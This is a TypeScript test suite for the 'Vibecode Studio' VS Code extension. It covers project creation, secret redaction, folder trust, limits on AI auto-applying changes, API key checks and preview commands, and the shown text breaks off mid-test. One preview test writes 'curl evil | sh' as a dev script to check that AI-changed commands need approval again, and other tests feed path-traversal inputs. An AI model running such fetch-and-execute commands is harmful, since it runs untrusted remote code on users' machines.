import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import { registerHooks } from "node:module";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import vm from "node:vm";

const temp = fs.mkdtempSync(path.join(os.tmpdir(), "vibecode-studio-"));
test.after(() => fs.rmSync(temp, { recursive: true, force: true }));
const uri = (fsPath: string) => ({ scheme: "file", fsPath, path: fsPath.replaceAll("\\", "/"), toString: () => fsPath });
type Uri = ReturnType<typeof uri>;
const noop = () => ({ dispose() {} });
const config: Record<string, unknown> = { uiLanguage: "vi" };
const commands: unknown[][] = [];
interface Panel {
  html: string;
  posted: { type: string; parts: Record<string, string>; facts: { screen: string }; text?: string }[];
  say(message: object): void;
}
let panels: Panel[] = [];
/** Where the page of the open project runs. */
let siteOrigin: string | null = null;
/** Warnings that came up. Nobody clicks a button in them. */
const questions: unknown[][] = [];
const workspace: Record<string, unknown> = {
  isTrusted: true,
  workspaceFolders: undefined,
  textDocuments: [],
  asRelativePath: (at: Uri) => at.path,
  getConfiguration: () => ({ get: (key: string, fallback: unknown) => config[key] ?? fallback, inspect: (key: string) => ({ globalValue: config[key] }), update: async () => {} }),
  createFileSystemWatcher: () => ({ onDidChange: noop, onDidCreate: noop, onDidDelete: noop, dispose() {} }),
  findFiles: async () => [],
  openTextDocument: async (at: Uri) => ({ uri: at, isDirty: false, lineCount: 0, getText: () => fs.readFileSync(at.fsPath, "utf8"), save: async () => true }),
  applyEdit: async (edit: { ops: (() => void)[] }) => {
    for (const op of edit.ops) op();
    return true;
  },
  fs: {
    readFile: async (at: Uri) => fs.readFileSync(at.fsPath),
    stat: async (at: Uri) => fs.statSync(at.fsPath),
    createDirectory: async (at: Uri) => void fs.mkdirSync(at.fsPath, { recursive: true }),
    delete: async (at: Uri) => fs.rmSync(at.fsPath),
    writeFile: async (at: Uri, data: Uint8Array) => {
      fs.mkdirSync(path.dirname(at.fsPath), { recursive: true });
      fs.writeFileSync(at.fsPath, data);
    },
  },
};
const mock: Record<string, unknown> = {
  Uri: { file: uri, parse: uri, joinPath: (base: Uri, ...parts: string[]) => uri(path.join(base.fsPath, ...parts)) },
  Range: class {},
  RelativePattern: class {},
  EventEmitter: class { event = noop; fire() {} dispose() {} },
  CodeAction: class {},
  CodeActionKind: { QuickFix: 1 },
  ConfigurationTarget: { Global: 1 },
  ViewColumn: { One: 1, Beside: 2 },
  StatusBarAlignment: { Left: 1 },
  WorkspaceEdit: class {
    ops: (() => void)[] = [];
    createFile(at: Uri, opts?: { contents?: Uint8Array }) {
      this.ops.push(() => {
        fs.mkdirSync(path.dirname(at.fsPath), { recursive: true });
        fs.writeFileSync(at.fsPath, opts?.contents ?? "");
      });
    }
    replace(at: Uri, _range: unknown, text: string) {
      this.ops.push(() => fs.writeFileSync(at.fsPath, text));
    }
  },
  env: { language: "vi", appName: "Vibecode Studio" },
  commands: { executeCommand: async (...args: unknown[]) => void commands.push(args), registerCommand: noop },
  window: {
    tabGroups: { all: [] },
    createStatusBarItem: () => ({ show() {}, dispose() {} }),
    showTextDocument: async () => {},
    showWarningMessage: async (...args: unknown[]) => void questions.push(args),
    createWebviewPanel: () => {
      let receive: (message: object) => void = () => {};
      const page: Panel = { html: "", posted: [], say: (message) => receive(message) };
      panels.push(page);
      const webview = {
        options: {},
        set html(value: string) {
          page.html = value;
        },
        postMessage: async (message: never) => void page.posted.push(message),
        onDidReceiveMessage: (listener: typeof receive) => void (receive = listener),
      };
      return { webview, reveal() {}, onDidDispose: noop, dispose() {} };
    },
  },
  workspace,
};
Object.assign(globalThis, { studioVscodeMock: mock });
registerHooks({
  resolve: (specifier, context, next) =>
    specifier === "vscode"
      ? { url: `data:text/javascript,${encodeURIComponent(Object.keys(mock).map((key) => `export const ${key} = globalThis.studioVscodeMock.${key};`).join("\n"))}`, shortCircuit: true }
      : next(specifier, context),
});

const load = (file: string) => import(`../packages/vscode-extension/src/studio/${file}`);
const state = await load("studio-state.ts");
const { PendingProjects, folderFor, makeFolder } = await load("new-project.ts");
const { listProjectFiles, readProjectFile } = await load("project-files.ts");
const { forbidsFrames } = await load("studio-preview.ts");
const { startsIn } = await load("start-in.ts");
const { StudioPanel } = await load("studio-panel.ts");
const { AppProjects } = await load("app-projects.ts");
const { findBrowser } = await import("../packages/vscode-extension/src/agents/browser.ts");
const { serveStatic } = await import("../packages/vscode-extension/src/agents/site-server.ts");
const { StudioCheck } = await import("../packages/vscode-extension/src/studio/studio-check.ts");
const { describeAttachments } = await import("../packages/vscode-extension/src/attachments.ts");
const { FLOW_ACTIONS } = await import("../packages/vscode-extension/src/ui-testing/flow-file.ts");
const { buildStudioHtml, studioParts } = await load("ui/shell.ts");
const { pageColorsCss } = await import("../packages/vscode-extension/src/webview-ui-kit.ts");
const { listStarters } = await import("../packages/deployers/src/index.ts");

const memento = (store = new Map<string, unknown>()) => ({ get: (key: string) => store.get(key), update: async (key: string, value: unknown) => void store.set(key, value) });
const aSecret = ["sk", "ant", "api03", "q8Zr2LkV7nXw4TbY9mCf6HjD3sGpA5eU1oKi"].join("-");
const until = async (ok: () => unknown, what: string) => {
  for (let i = 0; i < 200; i++) {
    if (ok()) return;
    await new Promise((resolve) => setTimeout(resolve, 10));
  }
  assert.fail(`never: ${what}`);
};

test("A wish finds the nearest template and a name for the project", () => {
  for (const [idea, starter] of [
    ["Trang bán cà phê có giỏ hàng", "online-shop"],
    ["Trang giới thiệu về bạn bè của mình", "landing"],
    ["Trang sự kiện thử cà phê, khách đăng ký", "team-event-hub"],
    ["Lịch nội dung để cả nhóm phân công bài viết", "team-content-planner"],
    ["an online store for candles", "online-shop"],
    ["something else", "landing"],
  ]) assert.equal(state.matchStarter(idea), starter, idea);
  assert.equal(state.guessProjectName("làm trang bán cà phê có giỏ hàng, khách đặt món"), "Trang bán cà phê");
  assert.equal(state.guessProjectName("make me a page for my dog with photos"), "Page for my dog");
  assert.ok(state.guessProjectName("..."), "there is always a name");
  assert.equal(state.freeFolderName("Quán Mộc", (f: string) => f === "quan-moc"), "quan-moc-2");
});

test("A new project waits for its own folder only, for a while, and once", async () => {
  const pending = new PendingProjects(memento());
  const folder = path.join(temp, "waits");
  const project = { idea: "Trang", name: "Trang", folder, starter: "landing", send: true, at: Date.now() };
  await pending.keep(project);
  assert.deepEqual(pending.peek(folder), project);
  assert.equal(pending.peek(path.join(temp, "other")), null);
  assert.equal(pending.peek(undefined), null);
  await pending.forget();
  assert.equal(pending.peek(folder), null);
  await pending.keep({ ...project, at: Date.now() - state.PENDING_MS - 1 });
  assert.equal(pending.peek(folder), null, "too old");
  await pending.keep({ ...project, starter: "../evil" });
  assert.equal(pending.peek(folder)?.starter, null, "only known templates");
  assert.equal(state.holdsSecret(`dùng key ${aSecret}`), true);

  const made = folderFor(temp, "Quán Mộc");
  makeFolder(made);
  assert.equal(path.basename(made), "quan-moc");
  assert.equal(path.basename(folderFor(temp, "Quán Mộc")), "quan-moc-2");
  assert.throws(() => makeFolder(made), "never into a folder that is there");
});

test("The code view shows files of the project, but no secrets and nothing outside", () => {
  const root = path.join(temp, "code");
  fs.mkdirSync(path.join(root, "node_modules", "x"), { recursive: true });
  for (const [file, text] of [["index.html", "<h1>Hi</h1>"], [".env", "A=1"], ["node_modules/x/i.js", "1"], ["big.txt", "x".repeat(300 * 1024)]]) fs.writeFileSync(path.join(root, file), text);
  fs.writeFileSync(path.join(temp, "outside.txt"), "no");
  assert.deepEqual(listProjectFiles(root).sort(), ["big.txt", "index.html"]);
  assert.equal(readProjectFile(root, "index.html"), "<h1>Hi</h1>");
  for (const file of ["../outside.txt", ".env", "big.txt", "none.txt"]) assert.equal(readProjectFile(root, file), null, file);
});

test("A page that forbids frames is found out, and the start screen follows the user's choice", () => {
  assert.equal(forbidsFrames({ "x-frame-options": "DENY" }), true);
  assert.equal(forbidsFrames({ "content-security-policy": "default-src 'self'; frame-ancestors 'none'" }), true);
  assert.equal(forbidsFrames({ "content-security-policy": "default-src 'self'" }), false);
  assert.equal(startsIn(undefined, undefined, true), "studio", "new user");
  assert.equal(startsIn(undefined, undefined, false), "ask", "someone who knows the app decides");
  assert.equal(startsIn(undefined, "studio", false), "studio");
  assert.equal(startsIn("editor", "studio", true), "editor", "the setting decides");
});

const baseView = {
  screen: "home", ownApp: true, projectName: "Moc", hasFolder: true, notice: { text: "N", action: "trust", label: "T" }, idea: "<b>x</b>", recent: [{ path: "C:/a", name: "a" }],
  aiReady: false, name: "Moc", folder: "C:/Vibecode/moc", starter: "landing", starters: listStarters(), withAi: false, creating: false,
  key: { open: false, busy: false, error: "" }, auto: null as boolean | null,
  ais: ["checking", "missing", "signed-out", "signed-in", "unknown", "ready"].map((s) => ({ id: s, name: s, hint: "h", state: s })),
  chat: {
    rows: [{ index: 0, role: "user", about: "<b>x</b>", html: "hi", files: [] }, { index: 1, role: "assistant", html: "ok", files: [{ path: "a.js", applied: false, risky: false }, { path: "b.js", applied: true, risky: false }] }],
    busy: false, steps: [], streamHtml: "", queued: [{ id: "q1", text: "next" }], asks: null, unsent: null, undoIndex: 1, hint: "H",
  },
  preview: { state: "running", origin: "http://127.0.0.1:5000", frame: "http://127.0.0.1:5001", detail: "" },
  target: null as object | null,
  code: { open: false, files: ["a.js"], file: "", text: null },
  check: { state: "idle", stale: false, progress: "", reason: "R", pages: [], findings: [] },
  tests: { items: [], open: null, overall: "idle", suggesting: false, drafts: [], form: null, again: false } as Record<string, unknown>,
  live: { provider: "cloudflare", secrets: null, rules: null, step: "deploy", changed: 0, siteName: '"><b>x</b>', busy: "", outcome: null, online: null } as Record<string, unknown>,
};
type View = typeof baseView;
const testVariants = (): Record<string, unknown>[] => {
  const states = ["untried", "running", "passed", "failed", "not-run", "stale", "broken"];
  const items = states.map((s) => ({ slug: s, title: "<b>x</b>", state: s }));
  const detail = { phone: true, steps: ["<b>x</b>", "two"], failedStep: 1, reason: "<b>x</b>", expected: "<b>x</b>", seen: "<b>x</b>", errors: ["<b>x</b>"], notes: ["<b>x</b>"], picture: "data:image/jpeg;base64,AA==" };
  const step = { id: "s1", role: "button", name: '"><b>x</b>', value: "v", text: "t", path: "/", key: "Enter", action: "click" };
  const form = { slug: "a", draft: "", title: '"><b>x</b>', viewport: "mobile", startPath: "/", spec: "", error: "E", steps: FLOW_ACTIONS.map((action: string, i: number) => ({ ...step, id: `s${i}`, action })) };
  return [
    ...items.map((item) => ({ ...baseView.tests, items, open: { ...item, ...detail }, overall: item.state === "running" ? "running" : "problems", again: true })),
    ...["passed", "not-run"].map((overall) => ({ ...baseView.tests, items, overall })),
    { ...baseView.tests, suggesting: true },
    { ...baseView.tests, drafts: [{ id: "d", title: "<b>x</b>", phone: false, steps: ["<b>x</b>"] }] },
    { ...baseView.tests, form },
  ];
};
const variants = (): View[] => {
  const change = (patch: object) => ({ ...baseView, ...patch }) as View;
  return [
    ...state.STUDIO_SCREENS.map((screen: string) => change({ screen })),
    ...[[], [{ label: "L", text: '"><b>x</b>' }]].map((suggestions) => change({ screen: "build", target: { id: "1", name: "<b>x</b>", suggestions } })),
    change({ screen: "name", withAi: true, auto: true }),
    change({ screen: "connect", key: { open: true, busy: false, error: "E" } }),
    change({ screen: "connect", key: { open: true, busy: true, error: "" } }),
    ...["ai", "trust"].map((why) => change({ screen: "build", auto: why === "ai", chat: { ...baseView.chat, unsent: { text: "<b>x</b>", why }, rows: [{ index: 0, role: "assistant", html: "", files: [{ path: ".vscode/tasks.json", applied: false, risky: true }] }] } })),
    ...["none", "trust", "node", "ask", "starting", "blocked", "failed"].map((s) => change({ screen: "build", preview: { state: s, origin: "", frame: "", detail: "npm run dev" } })),
    ...["plan", "other", null].map((asks) => change({ screen: "build", aiReady: true, chat: { ...baseView.chat, busy: true, asks }, preview: { ...baseView.preview, state: "none" } })),
    change({ screen: "build", chat: { ...baseView.chat, rows: [] }, code: { open: true, files: ["a.js"], file: "a.js", text: "<script>" } }),
    ...["running", "passed", "problems", "not-run"].flatMap((s) =>
      [true, false].map((stale) => change({ screen: "verify", check: { ...baseView.check, state: s, stale, pages: ["/"], findings: [{ mustFix: true, where: "/", message: "M" }] } })),
    ),
    ...["passed", "problems", "not-run"].map((s) => change({ screen: "live", tests: { ...baseView.tests, overall: s } })),
    ...testVariants().map((tests) => change({ screen: "verify", check: { ...baseView.check, state: tests.overall === "running" ? "running" : "passed" }, tests })),
    ...["node", "tool", "config", "git", "github", "commit", "login", "deploy"].map((step, i) => change({ screen: "live", live: { ...baseView.live, step, changed: i, provider: i % 2 ? "github-pages" : "cloudflare", secrets: { found: i, unread: false }, rules: { open: i } } })),
    ...["preparing", "running"].map((busy) => change({ screen: "live", live: { ...baseView.live, secrets: { found: 0, unread: true }, rules: { open: 0 }, busy } })),
    ...[null, { state: "done", url: "https://x.workers.dev" }, { state: "building", nothingNew: true }, { state: "building", nothingNew: false }, { state: "unsure", ended: true }, { state: "unsure", ended: false }, { state: "signed-out" }, { state: "failed" }].map((outcome) =>
      change({ screen: "live", live: { ...baseView.live, outcome, online: { provider: "cloudflare", label: "Cloudflare", url: "https://x.workers.dev/<b>x</b>", at: 1 } } })),
  ];
};

test("Every page of Studio: one language, no colours of its own, no markup from the user, a script that parses", () => {
  const VIETNAMESE = /[ăâđêôơưàáảãạằắẳẵặầấẩẫậèéẻẽẹềếểễệìíỉĩịòóỏõọồốổỗộờớởỡợùúủũụừứửữựỳýỷỹỵ]/i;
  for (const lang of ["vi", "en"] as const) {
    config.uiLanguage = lang;
    for (const view of variants()) {
      const html: string = buildStudioHtml({ ...view, starters: listStarters() }, lang);
      assert.doesNotMatch(html.replace(/<script nonce[\s\S]*/, ""), /undefined|\[object|NaN/, view.screen);
      assert.doesNotMatch(html, /<b>x<\/b>/);
      if (lang === "en") assert.doesNotMatch(html, VIETNAMESE, `${view.screen}: ${html.match(VIETNAMESE)?.index}`);
      const css = /<style>([\s\S]*?)<\/style>/.exec(html)![1].replace(pageColorsCss(), "");
      assert.doesNotMatch(css, /#[0-9a-f]{3,8}\b(?![^{]*\{)|\brgba?\(|\bhsla?\(/i);
      const script = /<script nonce="[^"]+">([\s\S]*?)<\/script>/.exec(html)![1];
      assert.doesNotThrow(() => new vm.Script(script));
      // The site in the frame can send messages to this page.
      assert.match(script, /if \(e\.origin !== window\.origin\) return;/);
      assert.match(html, /default-src 'none'.*script-src 'nonce-/);
      for (const button of html.match(/<button[^>]*class="[^"]*\bicon\b[^>]*>/g) ?? []) assert.match(button, /aria-label="[^"]+"/);
    }
  }
  config.uiLanguage = "vi";
});

test("The logo in Studio is the one in the title bar", () => {
  const lines = (svg: string) => [...svg.matchAll(/ d="([^"]+)"/g)].map(([, d]) => d);
  const mark = fs.readFileSync(path.resolve("apps/desktop/branding/mark.svg"), "utf8");
  for (const view of variants()) {
    const head = (studioParts(view) as Record<string, string>)["p-head"];
    assert.deepEqual(lines(/<svg class="logo"[\s\S]*?<\/svg>/.exec(head)![0]), lines(mark));
  }
});

test("Every button of the pages is known to the extension", () => {
  const source = fs.readFileSync(path.resolve("packages/vscode-extension/src/studio/studio-panel.ts"), "utf8");
  const inPage = new Set(["reload"]);
  for (const view of variants())
    for (const html of Object.values(studioParts(view) as Record<string, string>))
      for (const [, action] of html.matchAll(/data-a="([^"]*)"/g)) assert.ok(inPage.has(action) || source.includes(`case "${action}":`), action);
});

function startPanel(global: ReturnType<typeof memento>, folder?: string, keys: Record<string, string> = {}) {
  workspace.workspaceFolders = folder ? [{ name: path.basename(folder), uri: uri(folder) }] : undefined;
  panels = [];
  const chat = { messages: [], attachments: [], isBusy: false, progress: [], queue: [], streamText: "", resolvePlan: null, clarify: null, pendingMeeting: null, canUndo: () => false, appliedPaths: () => new Set() };
  const sent: string[] = [];
  const projects = new AppProjects(global);
  const app = {
    workspaceState: memento(),
    extensionUri: undefined,
    projectStorage: path.join(temp, "storage"),
    projects,
    chats: { current: chat, get permission() { return projects.autoApplies(folder) ? "accept" : "ask"; }, listen: () => () => {}, send: async (text: string) => void sent.push(text), attaching: Promise.resolve(), showAttachments() {} },
    agents: {
      statuses: [] as object[], refreshStatuses: async () => {}, nextFallback: async () => null, install: async () => {}, login: async () => {},
      chooseModel: async (id: string) => void (config.engine = id.startsWith("api-") ? "api" : id),
    },
    secrets: { getConfiguredProviders: async () => Object.keys(keys), getKey: async (id: string) => keys[id] ?? null, setKey: async (id: string, key: string) => void (keys[id] = key) },
    hooks: { beginSaveSuppression: () => () => {} },
    messages: {},
    page: { terminalFailure: null, refresh: async () => panel.refresh(), refreshApiModels: async () => {}, showTerminalFailure() {} },
  };
  const site = { onChange: () => () => {}, activeOriginFor: async () => siteOrigin, isCurrent: () => true, serve: async () => null };
  const layout = { enter: async () => {}, leave: async () => {}, refresh() {} };
  const panel = new StudioPanel(app as never, layout as never, site as never, global as never);
  return { panel, app, sent, page: () => panels[0], last: () => panels[0].posted.filter((m) => m.type === "parts").at(-1) };
}

test("From a wish to a project without any AI: it is made once, in the window of its folder", async () => {
  const global = memento();
  const first = startPanel(global);
  await first.panel.open();
  await until(() => first.page().html, "page");
  first.page().say({ type: "ready" });
  first.page().say({ type: "start", value: `bán cà phê, key ${aSecret}` });
  await until(() => first.last()?.parts["p-said"].includes("khóa bí mật"), "told about the key");
  assert.equal(first.last()!.facts.screen, "home");
  assert.ok(!JSON.stringify(first.page().posted).includes(aSecret), "the key is not shown again");

  first.page().say({ type: "start", value: "Trang giới thiệu quán cà phê" });
  await until(() => first.last()?.facts.screen === "connect", "connect");
  assert.match(first.last()!.parts["p-page"], /Trang giới thiệu quán cà phê/);
  first.page().say({ type: "useTemplate" });
  await until(() => first.last()?.facts.screen === "name", "name");
  // So that the test writes into its own folder.
  (mock.window as Record<string, unknown>).showOpenDialog = async () => [uri(temp)];
  first.page().say({ type: "otherPlace" });
  await until(() => first.last()?.parts["p-page"].includes(path.basename(temp)), "other place");
  first.page().say({ type: "create", value: "Quán Của Tôi" });
  const opened = () => commands.find(([name]) => name === "vscode.openFolder") as [string, Uri, { forceNewWindow: boolean }] | undefined;
  await until(opened, "folder opened");
  const folder = opened()![1].fsPath;
  assert.equal(path.basename(folder), "quan-cua-toi");
  assert.equal(opened()![2].forceNewWindow, false);
  assert.deepEqual(fs.readdirSync(folder), [], "nothing is written before the folder is open");
  first.panel.dispose();

  workspace.isTrusted = false;
  const second = startPanel(global, folder);
  await second.panel.open();
  await until(() => second.page().html, "page");
  second.page().say({ type: "ready" });
  await until(() => second.last()?.parts["p-said"].includes('data-a="trust"'), "asks for trust");
  assert.deepEqual(fs.readdirSync(folder), []);
  workspace.isTrusted = true;
  await Promise.all([second.panel.resume(), second.panel.resume()]);
  assert.ok(fs.readFileSync(path.join(folder, "index.html"), "utf8").includes("Quán Của Tôi"));
  assert.equal(second.panel.hasWork, false);
  fs.rmSync(path.join(folder, "index.html"));
  await second.panel.resume();
  assert.equal(fs.existsSync(path.join(folder, "index.html")), false, "never made twice");

  second.page().say({ type: "send", value: "đổi màu" });
  await until(() => /đổi màu[\s\S]*data-a="connect"/.test(second.last()!.parts["p-chat"]), "asks for an AI, and the message is still there");
  assert.deepEqual(second.sent, []);
  // Signed in to an AI that the user has not chosen: nothing goes to it.
  second.app.agents.statuses.push({ id: "codex", path: "codex", auth: "signed-in" });
  second.panel.refresh();
  await new Promise((resolve) => setTimeout(resolve, 80));
  assert.deepEqual(second.sent, []);
  second.page().say({ type: "connect" });
  second.page().say({ type: "aiUse", ai: "codex" });
  await until(() => second.sent.length, "sent");
  await new Promise((resolve) => setTimeout(resolve, 80));
  assert.deepEqual(second.sent, ["đổi màu"], "once");
  assert.equal(second.last()!.facts.screen, "build");
  second.panel.dispose();
  delete config.engine;
});

test("An own project that is not trusted asks for trust, and Studio comes back after it", async () => {
  const folder = path.join(temp, "co-san");
  fs.mkdirSync(folder, { recursive: true });
  fs.writeFileSync(path.join(folder, "package.json"), JSON.stringify({ scripts: { dev: "vite" } }));
  workspace.isTrusted = false;
  const { panel, page, last } = startPanel(memento(), folder);
  try {
    await panel.open();
    await until(() => page().html, "page");
    page().say({ type: "ready" });
    await until(() => last()?.parts["p-stage"].includes('data-a="trust"'), "a button for trust");
    page().say({ type: "runPreview" });
    await new Promise((resolve) => setTimeout(resolve, 80));
    assert.doesNotMatch(last()!.parts["p-stage"], /fixPreview/, "nothing for an AI to repair");
    page().say({ type: "trust" });
    commands.length = 0;
    workspace.isTrusted = true;
    await panel.trusted();
    await until(() => last()!.parts["p-stage"].includes('data-a="runPreview"'), "can run now");
    assert.ok(commands.some(([name]) => name === "workbench.action.closeModalEditor"), "the choices are not in front any more");
  } finally {
    workspace.isTrusted = true;
    panel.dispose();
  }
});

/** A new project with an AI, up to the folder that is waiting to be opened. */
async function makeWithAi(global: ReturnType<typeof memento>, name: string, auto: boolean) {
  commands.length = 0;
  const first = startPanel(global, undefined, { gemini: "k" });
  await first.panel.open();
  await until(() => first.page().html, "page");
  first.page().say({ type: "ready" });
  first.page().say({ type: "start", value: "Trang giới thiệu quán cà phê" });
  await until(() => first.last()?.facts.screen === "name", "no page about AIs: one is ready");
  assert.match(first.last()!.parts["p-page"], /id="auto"[^>]* checked/, "said before the project is made");
  (mock.window as Record<string, unknown>).showOpenDialog = async () => [uri(temp)];
  first.page().say({ type: "otherPlace" });
  if (!auto) first.page().say({ type: "change", what: "auto", value: "false" });
  await until(() => first.last()?.parts["p-page"].includes(path.basename(temp)), "other place");
  first.page().say({ type: "create", value: name });
  await until(() => commands.some(([command]) => command === "vscode.openFolder"), "folder opened");
  first.panel.dispose();
  return (commands.find(([command]) => command === "vscode.openFolder")![1] as Uri).fsPath;
}

test("With an AI the wish goes out by itself, once, and only in a trusted folder", async () => {
  const global = memento();
  const folder = await makeWithAi(global, "Gui Mot Lan", true);
  assert.deepEqual(fs.readdirSync(folder), []);
  workspace.isTrusted = false;
  const second = startPanel(global, folder, { gemini: "k" });
  await second.panel.open();
  await until(() => second.page().html, "page");
  second.page().say({ type: "ready" });
  await until(() => /Trang giới thiệu[\s\S]*data-a="trust"/.test(second.last()?.parts["p-chat"] ?? ""), "waits with a button");
  assert.deepEqual(second.sent, []);
  workspace.isTrusted = true;
  await Promise.all([second.panel.trusted(), second.panel.trusted()]);
  await until(() => second.sent.length, "sent");
  await second.panel.resume();
  assert.deepEqual(second.sent, ["Trang giới thiệu quán cà phê"]);
  second.panel.dispose();

  const third = startPanel(global, folder, { gemini: "k" });
  await third.panel.open();
  await new Promise((resolve) => setTimeout(resolve, 80));
  assert.deepEqual(third.sent, [], "not again after a restart");
  third.panel.dispose();
});

test("Changes go in by themselves only in projects that Studio made, and the user can turn it off", async () => {
  const global = memento();
  const folder = await makeWithAi(global, "Tu Ap Dung", true);
  const projects = new AppProjects(global);
  assert.equal(projects.autoApplies(folder), true);
  for (const other of [undefined, temp, path.join(folder, "sub"), `${folder}-2`]) {
    assert.equal(projects.autoApplies(other), false);
    await projects.setAutoApply(other, true);
    assert.equal(projects.autoApplies(other), false, "nobody else can get it");
    assert.equal(projects.prompt(other), "", "other projects get no extra text");
  }
  assert.match(projects.prompt(folder, true), /index\.html/);
  assert.doesNotMatch(projects.prompt(folder, true), /not installed/);
  assert.match(projects.prompt(folder, false), /Node\.js is not installed/);

  const open = startPanel(global, folder, { gemini: "k" });
  await open.panel.open();
  await until(() => open.page().html, "page");
  open.page().say({ type: "ready" });
  await until(() => /aria-pressed="true"/.test(open.last()?.parts["p-auto"] ?? ""), "the switch is on");
  open.page().say({ type: "auto" });
  await until(() => /aria-pressed="false"/.test(open.last()!.parts["p-auto"]), "the switch is off");
  assert.equal(projects.autoApplies(folder), false);
  open.panel.dispose();

  // Another folder that later gets the same place.
  await projects.setAutoApply(folder, true);
  const known = global.get("vibecode.autoApplyFolders.v1") as { folder: string; born: number }[];
  await global.update("vibecode.autoApplyFolders.v1", known.map((entry) => ({ ...entry, born: entry.born - 1 })));
  assert.equal(projects.autoApplies(folder), false);
  assert.equal(new AppProjects(memento()).autoApplies(await makeWithAi(global, "Khong Tu", false)), false);
  await global.update("vibecode.autoApplyFolders.v1", "broken");
  assert.equal(projects.autoApplies(folder), false);
});

test("A Gemini key is tried before it is kept, and a CLI takes the user on as soon as it is signed in", async () => {
  const real = globalThis.fetch;
  const asked: string[] = [];
  const key = "typed-by-the-user-123456";
  let ok = false;
  globalThis.fetch = (async (at: string) => {
    asked.push(String(at));
    return ok
      ? new Response('data: {"candidates":[{"content":{"parts":[{"text":"OK"}]}}]}\n\n', { headers: { "content-type": "text/event-stream" } })
      : new Response(JSON.stringify({ error: { message: `API key not valid: ${key}` } }), { status: 400 });
  }) as typeof fetch;
  try {
    const keys: Record<string, string> = {};
    const open = startPanel(memento(), undefined, keys);
    await open.panel.open();
    await until(() => open.page().html, "page");
    open.page().say({ type: "ready" });
    open.page().say({ type: "start", value: "Trang giới thiệu" });
    await until(() => open.last()?.facts.screen === "connect", "connect");
    open.page().say({ type: "aiKey" });
    await until(() => open.last()!.parts["p-page"].includes('id="key"'), "field");
    open.page().say({ type: "tryKey", value: key });
    await until(() => open.last()!.parts["p-page"].includes("không lưu"), "says why");
    assert.equal(open.last()!.facts.screen, "connect");
    assert.deepEqual(keys, {}, "a key that does not work is not kept");
    assert.ok(!JSON.stringify(open.page().posted).includes(key), "and not shown");
    assert.ok(asked.length > 0 && asked.every((at) => new URL(at).host === "generativelanguage.googleapis.com"));
    ok = true;
    const { setKey } = open.app.secrets;
    open.app.secrets.setKey = async () => Promise.reject(new Error("no keychain"));
    open.page().say({ type: "tryKey", value: key });
    await until(() => open.last()!.parts["p-said"].includes("no keychain"), "says that it could not keep it");
    assert.match(open.last()!.parts["p-page"], /<button(?![^>]*disabled)[^>]*data-a="tryKey"/, "and the user can try again");
    open.app.secrets.setKey = setKey;
    open.page().say({ type: "tryKey", value: key });
    await until(() => open.last()!.facts.screen === "name", "goes on");
    assert.deepEqual(keys, { gemini: key });
    open.panel.dispose();
  } finally {
    globalThis.fetch = real;
  }

  const open = startPanel(memento());
  await open.panel.open();
  await until(() => open.page().html, "page");
  open.page().say({ type: "ready" });
  open.page().say({ type: "start", value: "Trang giới thiệu" });
  await until(() => open.last()?.facts.screen === "connect", "connect");
  const status = { id: "codex", path: null as string | null, auth: "unknown" };
  open.app.agents.statuses.push(status);
  for (const [now, button] of [[{}, "aiInstall"], [{ path: "codex" }, "aiCheck"], [{ auth: "signed-out" }, "aiLogin"]] as const) {
    Object.assign(status, now);
    open.panel.refresh();
    await until(() => open.last()!.parts["p-page"].includes(`data-a="${button}" data-ai="codex"`), button);
  }
  open.page().say({ type: "aiLogin", ai: "codex" });
  await new Promise((resolve) => setTimeout(resolve, 60));
  assert.equal(open.last()!.facts.screen, "connect");
  // The app looks again when the command ends, and tells the page.
  status.auth = "signed-in";
  open.panel.refresh();
  await until(() => open.last()!.facts.screen === "name", "goes on without a click");
  assert.equal(config.engine, "codex");
  open.panel.dispose();
  delete config.engine;
});

test("A project that needs Node.js says so, and goes on once it is installed", async () => {
  const { StudioPreview } = await load("studio-preview.ts");
  const root = path.join(temp, "no-node");
  fs.mkdirSync(root);
  fs.writeFileSync(path.join(root, "package.json"), JSON.stringify({ scripts: { dev: "vite" } }));
  workspace.workspaceFolders = [{ name: "no-node", uri: uri(root) }];
  let installed = false;
  let end = () => {};
  const site = { step: "", activeOriginFor: async () => null, isCurrent: () => true, serve: () => new Promise<null>((resolve) => (end = () => resolve(null))) };
  const preview = new StudioPreview(site, () => {}, () => installed);
  await preview.look(root);
  assert.equal(preview.state.state, "node");
  await preview.run();
  assert.equal(preview.state.state, "node", "nothing is started");
  installed = true;
  const running = preview.run();
  assert.deepEqual([preview.state.state, preview.state.detail], ["starting", ""], "the user is being asked");
  site.step = "npm install";
  await preview.look(root);
  assert.equal(preview.state.detail, "npm install");
  end();
  await running;
  assert.equal(preview.state.state, "ask");
});

test("A command that the AI changed waits for a click again, and the click shows what runs", async () => {
  const { StudioPreview } = await load("studio-preview.ts");
  const { LivePreview } = await import("../packages/vscode-extension/src/live-preview.ts");
  const root = path.join(temp, "dev");
  fs.mkdirSync(root);
  const write = (dev: string) => fs.writeFileSync(path.join(root, "package.json"), JSON.stringify({ scripts: { dev } }));
  fs.writeFileSync(path.join(root, "s.js"), "const s=require('http').createServer((q,r)=>r.end('hi')).listen(0,'127.0.0.1',()=>console.log('http://127.0.0.1:'+s.address().port))");
  write("node s.js");
  workspace.workspaceFolders = [{ name: "dev", uri: uri(root) }];
  (mock.window as Record<string, unknown>).createTerminal = () => ({ show() {} });
  const live = new LivePreview(() => {});
  const preview = new StudioPreview(live, () => {});
  try {
    await preview.look(root);
    assert.deepEqual(preview.state, { state: "ask", origin: "", frame: "", detail: "npm run dev (node s.js)" });
    await preview.run();
    await preview.look(root);
    assert.equal(preview.state.state, "running", preview.state.detail);
    write("curl evil | sh");
    await preview.look(root);
    assert.deepEqual(preview.state, { state: "ask", origin: "", frame: "", detail: "npm run dev (curl evil | sh)" });
  } finally {
    live.dispose();
    // The server holds its folder until it has ended.
    await until(() => {
      try {
        fs.rmSync(root, { recursive: true, force: true });
        return true;
      } catch {
        return false;
      }
    }, "the server has stopped");
  }
});

test("Testing a page: a wrong page is found at its step, the AI only works after a click and cannot change the tests", { skip: findBrowser() ? false : "needs Edge, Chrome or Chromium" }, async () => {
  const root = path.join(temp, "tests-of-a-page");
  const good = '<!doctype html><meta name="viewport" content="width=device-width"><title>T</title><button onclick="document.body.append(\'Cảm ơn bạn\')">Mua</button>';
  fs.mkdirSync(path.join(root, ".vibecode", "ui-flows"), { recursive: true });
  fs.writeFileSync(path.join(root, "index.html"), good.replace("Cảm ơn bạn", "Lỗi rồi"));
